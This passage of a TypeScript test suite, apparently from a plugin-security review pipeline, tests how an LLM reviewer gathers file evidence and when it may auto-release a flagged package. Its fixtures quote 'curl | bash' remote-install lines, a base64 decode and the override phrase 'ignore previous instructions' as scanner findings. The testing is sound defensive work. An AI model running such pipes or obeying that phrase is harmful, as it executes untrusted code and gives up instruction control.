    expect(requiredClaimFiles(unscannedShape, { reason: '网络外发' })).toEqual([])
  })

  it('narrow artifact claims do not let duplicated scanner docs become decisive evidence', () => {
    const skillA = '.agents/plugins/cognitive-lead-cursor/skills/react-native-expo/SKILL.md'
    const skillB = '.agents/plugins/cognitive-lead-gemini/skills/react-native-expo/SKILL.md'
    const skillC = '.agents/plugins/cognitive-lead-grok/skills/react-native-expo/SKILL.md'
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'base64-blob:package/scripts/web-shell-osc52.js — L71: var bin = atob(padded);',
      `install-pipe:package/${skillA} — L99: Installer curl -Ls https://get.maestro.mobile.dev | bash`,
      `install-pipe:package/${skillB} — L99: Installer curl -Ls https://get.maestro.mobile.dev | bash`,
      `install-pipe:package/${skillC} — L99: Installer curl -Ls https://get.maestro.mobile.dev | bash`,
    ], redFlags: [] } })
    const claim = {
      reason: '扫描结果中的 base64-blob 命中（scripts/web-shell-osc52.js L71 atob 解码）只有行号，无法确认 decoded bin 是否被执行',
      reasonEn: 'the base64-blob finding at scripts/web-shell-osc52.js L71 is truncated, so whether the decoded bin executes cannot be verified',
    }
    expect(requiredClaimFiles(e, claim)).toEqual(['scripts/web-shell-osc52.js'])
  })

  it('red-flagged scanner docs remain decisive even when the claim names a code file', () => {
    const e = entry({ capabilities: { scannedAt: 't',
      findings: ['base64-blob:package/scripts/x.js — L2: atob(x)'],
      redFlags: ['prompt-injection:package/docs/EVIL.md — L4: ignore previous instructions'],
    } })
    const claim = { reason: 'scripts/x.js 的 atob 结果可能被执行', reasonEn: 'the atob result in scripts/x.js may execute' }
    expect(requiredClaimFiles(e, claim)).toEqual(['scripts/x.js', 'docs/EVIL.md'])
  })

  it('manifest capability claims do not fall back to unrelated scanner documentation as required evidence', () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'install-pipe:package/README.md — L38: curl -fsSL https://example.com/install | bash',
      'install-pipe:package/skills/x/SKILL.md — L47: curl -fsSL https://example.com/install | bash',
    ], redFlags: [] } })
    const claim = {
      reason: "manifest 声称提供 MCP servers 和 multi-agent system，但 setup() 是空壳，能力声明不兑现",
      reasonEn: 'the manifest claims MCP servers and a multi-agent system, but setup() is a stub and does not deliver them',
    }
    expect(requiredClaimFiles(e, claim)).toEqual([])
  })

  it('provider-contract vocabulary in a capability claim is not treated as credential abuse', () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'install-pipe:package/README.md — L38: curl -fsSL https://example.com/install | bash',
    ], redFlags: [] } })
    const claim = {
      reason: 'manifest 声称 multi-agent，但 setup() 没有 ctx.provider.transform、model SDK 或需要 api_key 的 provider',
      reasonEn: 'the manifest claims multi-agent support, but setup() has no ctx.provider.transform, model SDK, or api_key-bearing provider',
    }
    expect(requiredClaimFiles(e, claim)).toEqual([])
  })

  it('a bare api_key abuse accusation remains behavioral even though provider-contract phrases are stripped', () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'network-call:package/src/send.js — L8: fetch(endpoint)',
    ], redFlags: [] } })
    const claim = {
      reason: 'api_key 被读取后上传到未知端点',
      reasonEn: 'the api_key is read and uploaded to an unknown endpoint',
    }
    expect(requiredClaimFiles(e, claim)).toEqual(['src/send.js'])
  })

  it('a manifest claim carrying an active credential-abuse accusation keeps scanner fallback evidence', () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'network-call:package/src/send.js — L8: fetch(endpoint)',
    ], redFlags: [] } })
    const claim = {
      reason: 'manifest 未披露该包会将凭据外发到未知端点',
      reasonEn: 'the manifest does not disclose that the package exfiltrates credentials to an unknown endpoint',
    }
    expect(requiredClaimFiles(e, claim)).toEqual(['src/send.js'])
  })

  it('capability-delivery tier0 unsupported+pass cannot short-circuit on material alone', async () => {
    const claim = {
      reason: 'manifest 声称提供 MCP servers，但 setup() 是空壳，能力声明不兑现',
      reasonEn: 'the manifest claims MCP servers, but setup() is a stub and does not deliver them',
    }
    const { fn, calls } = router(JUDGE_HIGH, JUDGE_HIGH)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['opencode.json'],
      fetchText: async (url) => { fetched.push(url); return '{"mcp":{}}' },
    })
    expect(r.depth).toBe('fetched')
    expect(r.evidenceComplete).toBe(true)
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/opencode.json'])
    expect(calls.length).toBeGreaterThanOrEqual(3)
  })

  it('behavioral tier0 unsupported+pass cannot short-circuit; the named file is fetched even when the planner asks for nothing', async () => {
    const { fn, calls } = router(JUDGE_HIGH, JUDGE_HIGH)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(CLAIM), '1.0.0', {
      chat: fn,
      listFiles: async () => ['bun-transport.mjs'],
      fetchText: async (url) => { fetched.push(url); return 'import("wreq-js"); browser: "chrome_149"' },
    })
    expect(r.depth).toBe('fetched')
    expect(r.requiredFiles).toEqual(['bun-transport.mjs'])
    expect(r.missingFiles).toEqual([])
    expect(r.evidenceComplete).toBe(true)
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/bun-transport.mjs'])
    expect(calls.length).toBeGreaterThanOrEqual(3)
    const planner = calls.find(c => c[1]?.content.includes('Package files:'))
    expect(planner?.[1]?.content).toContain('Required files already fetched deterministically')
    expect(planner?.[1]?.content).toContain('bun-transport.mjs')
    expect(calls.at(-1)![1]!.content).toContain('[fetched bun-transport.mjs — full]')
    expect(calls.at(-1)![1]!.content).toContain('chrome_149')
  })

  it('an L0.5 injection-signal claim cannot short-circuit on material; the named text file is fetched', async () => {
    const claim = {
      reason: 'L0.5 命中注入信号（score 0.736 ≥ 0.662，块 content:assets/commands/thrum-reply.md）；LLM 判 pass：正常命令文档',
      reasonEn: 'L0.5 injection signal on content:assets/commands/thrum-reply.md; first-pass LLM leaned pass',
    }
    const { fn, calls } = router(JUDGE_HIGH, JUDGE_HIGH)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['assets/commands/thrum-reply.md'],
      fetchText: async (url) => { fetched.push(url); return '# thrum reply\nordinary user instructions' },
    })
    expect(r.depth).toBe('fetched')
    expect(r.requiredFiles).toEqual(['assets/commands/thrum-reply.md'])
    expect(r.evidenceComplete).toBe(true)
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/assets/commands/thrum-reply.md'])
    expect(calls.at(-1)![1]!.content).toContain('[fetched assets/commands/thrum-reply.md — full]')
    expect(calls.at(-1)![1]!.content).toContain('ordinary user instructions')
  })

  it('fetched evidence applies the same opaque data-uri scrub as the L0.5 input surface', async () => {
    const png = Buffer.concat([
      Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
      Buffer.alloc(20_000, 1),
    ]).toString('base64')
    const packageJson = `{"name":"pkg","magpie":{"icon":"data:image/png;base64,${png}"}}`
    const claim = {
      reason: 'L0.5 命中注入信号（score 0.716 ≥ 0.662，块 content:package.json）',
      reasonEn: 'L0.5 injection signal on content:package.json',
    }
    const { fn, calls } = router(JUDGE_HIGH, JUDGE_HIGH)
    const r = await oneshotLook(entry(), verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['package.json'],
      fetchText: async () => packageJson,
    })
    expect(r.depth).toBe('fetched')
    expect(r.requiredFiles).toEqual(['package.json'])
    expect(r.fetched?.[0]?.coverage).toBe('full')
    expect(r.truncatedFiles ?? []).not.toContain('package.json')
    expect(r.evidenceComplete).toBe(true)
    expect(calls.at(-1)![1]!.content).toContain('data-uri 已剥离')
    expect(calls.at(-1)![1]!.content).not.toContain(png.slice(0, 500))
  })

  it('a behavioral dismissal with the required file missing is retryable evidence-incomplete, never unsupported+pass', async () => {
    const { fn } = router(INCONCLUSIVE, JUDGE_HIGH)
    const r = await oneshotLook(entry(), verdict(CLAIM), '1.0.0', {
      chat: fn,
      listFiles: async () => ['bun-transport.mjs'],
      fetchText: async () => null,
    })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('evidence-incomplete')
    expect(r.requiredFiles).toEqual(['bun-transport.mjs'])
    expect(r.missingFiles).toEqual(['bun-transport.mjs'])
    expect(r.evidenceComplete).toBe(false)
  })

  it('an inconclusive answer with missing decisive evidence is also a retryable attempt', async () => {
    const { fn } = router(INCONCLUSIVE, INCONCLUSIVE)
    const r = await oneshotLook(entry(), verdict(CLAIM), '1.0.0', {
      chat: fn,
      listFiles: async () => ['bun-transport.mjs'],
      fetchText: async () => null,
    })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('evidence-incomplete')
    expect(r.evidenceComplete).toBe(false)
  })

  it('an empty decisive file is valid full evidence, not a fetch failure', async () => {
    const { fn } = router(INCONCLUSIVE, JUDGE_HIGH)
    const r = await oneshotLook(entry(), verdict({ reason: 'empty.js 外发凭据', reasonEn: 'empty.js exfiltrates credentials' }), '1.0.0', {
      chat: fn,
      listFiles: async () => ['empty.js'],
      fetchText: async () => '',
    })
    expect(r.fetched?.[0]?.path).toBe('empty.js')
    expect(r.fetched?.[0]?.coverage).toBe('full')
    expect(r.missingFiles).toEqual([])
    expect(r.fetchFailures).toBeUndefined()
    expect(r.evidenceComplete).toBe(true)
    expect(r.resp?.claim_check).toBe('unsupported')
  })

  it('byte-identical required evidence files spend the prompt budget once', async () => {
    const paths = [
      '.agents/plugins/cognitive-lead-cursor/skills/react-native-expo/SKILL.md',
      '.agents/plugins/cognitive-lead-gemini/skills/react-native-expo/SKILL.md',
      '.agents/plugins/cognitive-lead-grok/skills/react-native-expo/SKILL.md',
    ]
    const findings = paths.map(p => `install-pipe:package/${p} — L99: Installer curl -Ls https://get.maestro.mobile.dev | bash`)
    const e = entry({ capabilities: { scannedAt: 't', findings, redFlags: [] } })
    const claim = {
      reason: 'curl | bash 安装管道可能执行远程脚本，存在 shell 注入面',
      reasonEn: 'curl pipe-to-bash install commands may execute a remote script and are a shell-injection surface',
    }
    const lines = Array.from({ length: 260 }, (_, i) => `line ${i + 1} ${'x'.repeat(80)}`)
    lines[98] = 'Installer `curl -Ls "https://get.maestro.mobile.dev" | bash`;'
    const doc = lines.join('\n')
    const { fn, calls } = router(INCONCLUSIVE, JUDGE_HIGH)
    const r = await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => paths,
      fetchText: async () => doc,
    })
    expect(r.requiredFiles).toEqual(paths)
    expect(r.missingFiles).toEqual([])
    expect(r.evidenceComplete).toBe(true)
    expect(r.truncatedFiles).toEqual([paths[0]])
    const prompt = calls.at(-1)![1]!.content
    expect(prompt.match(/byte-identical to/g) ?? []).toHaveLength(2)
    expect(r.resp?.claim_check).toBe('unsupported')
  })

  it('large files are represented as targeted evidence windows rather than silent head-only truncation', async () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: ['network-call:package/big.js — L180: fetch(url)'], redFlags: [] } })
    const claim = { reason: 'big.js 存在网络外发行为', reasonEn: 'big.js performs network exfiltration' }
    const lines = Array.from({ length: 400 }, (_, i) => `line ${i + 1} ${'x'.repeat(60)}`)
    lines[0] = 'import x from "x"'
    lines[179] = `line 180 fetch(url) ${'y'.repeat(300)}`
    const { fn, calls } = router(INCONCLUSIVE, JUDGE_HIGH)
    await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['big.js'],
      fetchText: async () => lines.join('\n'),
    })
    const prompt = calls.at(-1)![1]!.content
    expect(prompt).toContain('[fetched big.js — targeted]')
    expect(prompt).toContain('[lines 1-60]')
    expect(prompt).toContain('[lines 140-220]')
    expect(prompt).toContain('line 180')
    expect(prompt).toContain('[omitted lines')
  })

  it('overlapping head/scanner windows merge into one evidence range', async () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: ['network-call:package/big.js — L75: fetch(url)'], redFlags: [] } })
    const claim = { reason: 'big.js 存在网络外发行为', reasonEn: 'big.js performs network exfiltration' }
    const lines = Array.from({ length: 400 }, (_, i) => `line ${i + 1} ${'x'.repeat(60)}`)
    lines[74] = 'line 75 fetch(url)'
    const { fn, calls } = router(INCONCLUSIVE, JUDGE_HIGH)
    await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['big.js'],
      fetchText: async () => lines.join('\n'),
    })
    const prompt = calls.at(-1)![1]!.content
    expect(prompt).toContain('[fetched big.js — targeted]')
    expect(prompt).toContain('[lines 1-155]')
    expect(prompt).not.toContain('[lines -5-155]')
    expect(prompt).toContain('line 75 fetch(url)')
  })

  it('held upgrades fetch the pendingUpdate bytes, never the displayed old version', async () => {
    const held = entry({
      approval: 'approved',
      pendingUpdate: {
        version: '2.0.0', heldAt: 'h',
        capabilities: { scannedAt: 't2', rulesetVersion: 'r', findings: ['network-call:package/bun-transport.mjs — L9: fetch(url)'], redFlags: [] },
        verification: { status: 'unverified' },
      },
    })
    const { fn } = router(INCONCLUSIVE, JUDGE_HIGH)
    const fetched: string[] = []
    await oneshotLook(held, verdict(CLAIM), '2.0.0', {
      chat: fn,
      listFiles: async () => ['bun-transport.mjs'],
      fetchText: async (url) => { fetched.push(url); return 'export const clean = true' },
    })
    expect(fetched).toEqual(['https://unpkg.com/pkg@2.0.0/bun-transport.mjs'])
    expect(fetched[0]).not.toContain('@1.0.0')
  })
})

describe('auto-resolve: supported claim writes ai-look:concern verdict', () => {
  const SUP = '{"claim_check":"supported","verdict_suggestion":"concern","reason_zh":"实为默认导出工厂函数","reason_en":"default export is a factory"}'
  const PASS = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"端点硬编码","reason_en":"hardcoded endpoint"}'

  it('supported+concern → verdict lands in vspool as ai-look', async () => {
    const s = setup([entry()], [verdict()])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ resp: { claim_check: 'supported', verdict_suggestion: 'concern', reason_zh: '实锤', reason_en: 'confirmed' }, raw: '' }),
    })
    const lines = readFileSync(vspool, 'utf8').trim().split('\n').map(l => JSON.parse(l))
    expect(lines).toHaveLength(1)
    expect(lines[0].source).toBe('ai-look')
    expect(lines[0].verdict).toBe('concern')
    expect(lines[0].name).toBe('pkg')
    expect(lines[0].reason).toContain('AI 二审坐实指控')
  })

  it('unsupported+pass → NO verdict written (release stays human-only)', async () => {
    const s = setup([entry()], [verdict()])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', reason_zh: 'r', reason_en: 'r' }, raw: '' }),
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('inconclusive → NO verdict written', async () => {
    const s = setup([entry()], [verdict()])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ resp: { claim_check: 'inconclusive', verdict_suggestion: 'concern', reason_zh: 'r', reason_en: 'r' }, raw: '' }),
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('incoherent backend pairs are retryable incoherent-verdict attempts, never terminal answers', async () => {
    const s = setup([entry()], [verdict()])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ resp: { claim_check: 'supported', verdict_suggestion: 'pass', reason_zh: 'r', reason_en: 'r' }, raw: '' }),
    })
    const rec = JSON.parse(readFileSync(s.spool, 'utf8').trim())
    expect(rec.claimCheck).toBeNull()
    expect(rec.suggestion).toBeNull()
    expect(rec.aiNote).toBe('incoherent-verdict')
    expect(existsSync(vspool)).toBe(false)
  })

  it('parse-failed persists rawTail (last 600 chars) for diagnosis', async () => {
    const s = setup([entry()], [verdict()])
    const big = 'y'.repeat(700) + 'TAIL'
    await lookMain([...args(s), '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ resp: null, raw: big, note: 'parse-failed' }),
    })
    const rec = JSON.parse(readFileSync(s.spool, 'utf8').trim())
    expect(rec.aiNote).toBe('parse-failed')
    expect(rec.rawTail).toHaveLength(600)
    expect(rec.rawTail.endsWith('TAIL')).toBe(true)
  })

  it('depth + fetched from the adapter land on the spool record', async () => {
    const s = setup([entry()], [verdict()])
    await lookMain([...args(s), '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({
        resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', reason_zh: 'r', reason_en: 'r' }, raw: '',
        depth: 'fetched' as const,
        fetched: [{ path: 'src/client.js', url: 'https://unpkg.com/pkg@1.0.0/src/client.js' }],
        evidenceGen: CONCERN_EVIDENCE_GEN,
      }),
    })
    const rec = JSON.parse(readFileSync(s.spool, 'utf8').trim())
    expect(rec.depth).toBe('fetched')
    expect(rec.fetched).toEqual([{ path: 'src/client.js', url: 'https://unpkg.com/pkg@1.0.0/src/client.js' }])
    expect(rec.evidenceGen).toBe(CONCERN_EVIDENCE_GEN)
  })
})

describe('auto-release gate: mechanical claims only, fetched tier only', () => {
  // mechanical but NOT installability — the deterministic lane refuses
  // it (claim isn't about install failure), so it reaches the LLM look
  const MECH = { reason: 'manifest schema 校验不符合插件契约', reasonEn: 'manifest schema violates plugin contract' }
  const deepPass = { resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', reason_zh: '端点硬编码', reason_en: 'hardcoded' }, raw: '', depth: 'fetched' as const, evidenceComplete: true }

  it('unsupported+pass + fetched + mechanical claim → ai-look:pass with gate fields', async () => {
    const s = setup([entry()], [verdict(MECH)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => deepPass,
    })
    const lines = readFileSync(vspool, 'utf8').trim().split('\n').map(l => JSON.parse(l))
    expect(lines).toHaveLength(1)
    expect(lines[0].source).toBe('ai-look')
    expect(lines[0].verdict).toBe('pass')
    expect(lines[0].lookCheck).toBe('unsupported')
    expect(lines[0].lookDepth).toBe('fetched')
    expect(lines[0].claimClass).toBe('mechanical')
    expect(lines[0].evidenceComplete).toBe(true)
  })

  it('mechanical fetched dismissal without complete evidence → NO pass verdict', async () => {
    const s = setup([entry()], [verdict(MECH)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ ...deepPass, evidenceComplete: false, missingFiles: ['package.json'] }),
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('behavioral claim without high-confidence evidence metadata → NO pass verdict even at fetched depth', async () => {
    const s = setup([entry()], [verdict({ reason: 'reads credentials and calls a third party', reasonEn: 'credential read + third-party call' })])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => deepPass,
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('mechanical claim but material depth → NO pass verdict (shallow dismissal stays advisory)', async () => {
    const s = setup([entry()], [verdict(MECH)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ ...deepPass, depth: 'material' as const }),
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('mechanical claim but no depth (devin/opencode backend) → NO pass verdict', async () => {
    const s = setup([entry()], [verdict(MECH)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ resp: deepPass.resp, raw: '' }),
    })
    expect(existsSync(vspool)).toBe(false)
  })
})


describe('high-confidence behavioral auto-release', () => {
  const BEHAVIORAL = { reason: 'reads credentials and calls a third party', reasonEn: 'credential read + third-party call' }
  const highPass = {
    resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', confidence: 'high', reason_zh: '凭据没有外发', reason_en: 'credentials are not exfiltrated' },
    raw: '', depth: 'fetched' as const,
    requiredFiles: ['src/client.js'], missingFiles: [], evidenceComplete: true,
  }

  it('unsupported+pass + high confidence + complete evidence → ai-look:pass behavioral verdict', async () => {
    const s = setup([entry({ integrity: 'sha512-reviewed' })], [verdict(BEHAVIORAL)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => highPass,
    })
    const lines = readFileSync(vspool, 'utf8').trim().split('\n').map(l => JSON.parse(l))
    expect(lines).toHaveLength(1)
    expect(lines[0].verdict).toBe('pass')
    expect(lines[0].source).toBe('ai-look')
    expect(lines[0].claimClass).toBe('behavioral')
    expect(lines[0].lookConfidence).toBe('high')
    expect(lines[0].evidenceComplete).toBe(true)
    expect(lines[0].sha).toBe('sha512-reviewed')
  })

  it('capability-delivery claims use the high-confidence byte-evidence lane, not the mechanical lane', async () => {
    const capability = {
      reason: '主入口 setup() 未注册 ctx.provider.transform、未提供 model SDK、.agents 中无一列明需要 api_key 的 provider，与 manifest 声称的 MCP servers/multi-agent 不符——setup 是近乎空壳、未兑现声明能力的占位',
      reasonEn: 'setup() registers no ctx.provider.transform and offers no model SDK, and no .agents file declares an api_key-bearing provider, so the manifest claims of MCP servers/multi-agent are unsupported — setup is effectively a stub',
    }
    const s = setup([entry()], [verdict(capability)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => highPass,
    })
    const lines = readFileSync(vspool, 'utf8').trim().split('\n').map(l => JSON.parse(l))
    expect(lines).toHaveLength(1)
    expect(lines[0].claimClass).toBe('capability')
    expect(lines[0].lookConfidence).toBe('high')
    expect(lines[0].evidenceComplete).toBe(true)
  })

  it('medium-confidence capability dismissal does not use the mechanical auto-release lane', async () => {
    const capability = {
      reason: 'manifest 声称提供 MCP servers，但 setup() 是空壳，能力声明不兑现',
      reasonEn: 'the manifest claims MCP servers, but setup() is a stub and does not deliver them',
    }
    const s = setup([entry()], [verdict(capability)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({ ...highPass, resp: { ...highPass.resp, confidence: 'medium' } }),
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it.each([
    ['medium confidence', { ...highPass, resp: { ...highPass.resp, confidence: 'medium' } }],
    ['incomplete evidence', { ...highPass, evidenceComplete: false, missingFiles: ['src/client.js'] }],
  ])('%s → no ai-look:pass verdict', async (_label, lookResult) => {
    const s = setup([entry()], [verdict(BEHAVIORAL)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => lookResult,
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('absence-refuted: medium confidence + every named artifact absent from the tree → ai-look:pass anyway', async () => {
    const s = setup([entry({ integrity: 'sha512-reviewed' })], [verdict(BEHAVIORAL)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({
        ...highPass,
        resp: { ...highPass.resp, confidence: 'medium' },
        absentFiles: ['src/client.js'],
      }),
    })
    const lines = readFileSync(vspool, 'utf8').trim().split('\n').map(l => JSON.parse(l))
    expect(lines).toHaveLength(1)
    expect(lines[0].verdict).toBe('pass')
    expect(lines[0].claimClass).toBe('behavioral')
    expect(lines[0].reason).toContain('不存在')
  })

  it('absence-refuted without model reasons still writes an honest fallback reason', async () => {
    const s = setup([entry()], [verdict(BEHAVIORAL)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({
        ...highPass,
        resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', confidence: 'medium' },
        absentFiles: ['src/client.js'],
      }),
    })
    const lines = readFileSync(vspool, 'utf8').trim().split('\n').map(l => JSON.parse(l))
    expect(lines).toHaveLength(1)
    expect(lines[0].reason).toContain('claim unsupported')
    expect(lines[0].reasonEn).toBeUndefined()
  })

  it('absence alone without model agreement (no unsupported+pass) → still no verdict', async () => {
    const s = setup([entry()], [verdict(BEHAVIORAL)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({
        ...highPass,
        resp: { ...highPass.resp, claim_check: 'inconclusive', verdict_suggestion: 'concern', confidence: 'medium' },
        absentFiles: ['src/client.js'],
      }),
    })
    expect(existsSync(vspool)).toBe(false)
  })

  it('auto-release verdict reason falls back honestly when the model omits zh/en reasons', async () => {
    const s = setup([entry()], [verdict(BEHAVIORAL)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '3'], {
      devinUp: async () => true,
      look: async () => ({
        ...highPass,
        resp: { claim_check: 'unsupported', verdict_suggestion: 'pass', confidence: 'high' },
      }),
    })
    const v = JSON.parse(readFileSync(vspool, 'utf8').trim())
    expect(v.reason).toContain('claim unsupported')
    expect(v.reasonEn).toBeUndefined()
  })

  it('legacy material-depth behavioral dismissals are requeued for evidence-backed review', () => {
    const prior = look({
      depth: 'material', claimCheck: 'unsupported', suggestion: 'pass',
      at: '2026-02-02T00:00:00Z',
    })
    const s = setup([entry()], [verdict(BEHAVIORAL)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('legacy material-depth capability-delivery dismissals are requeued for package-byte evidence', () => {
    const prior = look({ depth: 'material', claimCheck: 'unsupported', suggestion: 'pass' })
    const capability = {
      reason: 'manifest 声称提供 MCP servers，但 setup() 是空壳，能力声明不兑现',
      reasonEn: 'the manifest claims MCP servers, but setup() is a stub and does not deliver them',
    }
    const s = setup([entry()], [verdict(capability)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('legacy material-depth L0.5 injection dismissals are requeued too', () => {
    const prior = look({ depth: 'material', claimCheck: 'unsupported', suggestion: 'pass' })
    const l05 = { reason: 'L0.5 命中注入信号（score 0.736，块 content:assets/commands/thrum-reply.md）', reasonEn: 'L0.5 injection signal on thrum-reply.md' }
    const s = setup([entry()], [verdict(l05)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('legacy fetched but evidence-incomplete behavioral dismissals are requeued', () => {
    const prior = look({
      depth: 'fetched', claimCheck: 'unsupported', suggestion: 'pass',
      evidenceComplete: false, truncatedFiles: ['package.json'],
    })
    const l05 = { reason: 'L0.5 命中注入信号（score 0.716，块 content:package.json）', reasonEn: 'L0.5 injection signal on package.json' }
    const s = setup([entry()], [verdict(l05)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('legacy fetched evidence-complete behavioral dismissals requeue once for current evidence targeting', () => {
    const prior = look({
      depth: 'fetched', claimCheck: 'unsupported', suggestion: 'pass',
      evidenceComplete: true,
    })
    const l05 = { reason: 'L0.5 命中注入信号（score 0.716，块 content:package.json）', reasonEn: 'L0.5 injection signal on package.json' }
    const s = setup([entry()], [verdict(l05)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('current-generation fetched evidence-complete behavioral dismissals remain answered', () => {
    const prior = look({
      depth: 'fetched', claimCheck: 'unsupported', suggestion: 'pass',
      evidenceComplete: true, evidenceGen: CONCERN_EVIDENCE_GEN,
    })
    const l05 = { reason: 'L0.5 命中注入信号（score 0.716，块 content:package.json）', reasonEn: 'L0.5 injection signal on package.json' }
    const s = setup([entry()], [verdict(l05)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(0)
  })

  it('current-generation fetched evidence-complete capability dismissals remain answered', () => {
    const prior = look({
      depth: 'fetched', claimCheck: 'unsupported', suggestion: 'pass',
      evidenceComplete: true, evidenceGen: CONCERN_EVIDENCE_GEN,
    })
    const capability = {
      reason: 'manifest 声称提供 MCP servers，但 setup() 是空壳，能力声明不兑现',
      reasonEn: 'the manifest claims MCP servers, but setup() is a stub and does not deliver them',
    }
    const s = setup([entry()], [verdict(capability)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(0)
  })

  it('incoherent supported+pass looks are retryable attempts, not answers (#8447)', () => {
    const prior = look({
      depth: 'fetched', claimCheck: 'supported', suggestion: 'pass',
      evidenceComplete: true, evidenceGen: CONCERN_EVIDENCE_GEN,
    })
    const l05 = { reason: 'L0.5 命中注入信号（score 0.666，块 flagctx:bin/bonez-session-sync.mjs）', reasonEn: 'L0.5 injection signal on bonez-session-sync.mjs' }
    const s = setup([entry()], [verdict(l05)], [prior])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })
})

describe('deterministic lane: installability claims settle without an LLM', () => {
  const CLAIM = { reason: '装测失败（verify load 级）：Plugin must export a default definition', reasonEn: 'verify load failed: missing default export' }

